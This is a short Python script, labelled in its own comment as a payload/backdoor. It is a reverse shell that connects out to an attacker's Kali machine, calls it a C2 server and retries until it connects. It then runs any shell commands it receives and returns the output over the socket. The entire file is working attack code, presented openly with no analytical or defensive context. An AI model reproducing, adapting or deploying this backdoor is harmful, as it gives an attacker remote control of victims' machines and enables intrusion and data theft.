import json
import os
import socket
import subprocess
import time

import config

# this is the payload/backdoor

KALI_BOX_IP = config.KALI_BOX_IP
LISTENER_PORT = config.LISTENER_PORT

            
def send(data):
    json_text = json.dumps(data)
    sock.send(json_text.encode('utf-8'))
    
def receive():
    receive_buffer = ''
    while True:
        try:
            receive_buffer += sock.recv(1024).decode('utf-8')
            return json.loads(receive_buffer)
        except ValueError:
            continue
        
def run():
    while True:
            command = receive()
            process = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE,
                                       stderr=subprocess.PIPE, stdin=subprocess.PIPE,
                                       universal_newlines=True)
            if (process.stdout and process.stderr):
                combined_output = process.stdout.read() + process.stderr.read()
                send(combined_output)

def server(ip, port):
    global sock
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    while True:
        try:
            sock.connect((ip, port))
            print("Connected to C2 server")
            break
        except ConnectionRefusedError:
            print(f"Connection refused, retrying in 5 seconds...")
            time.sleep(5)  # Wait and retry
            
server(KALI_BOX_IP, LISTENER_PORT)
run()
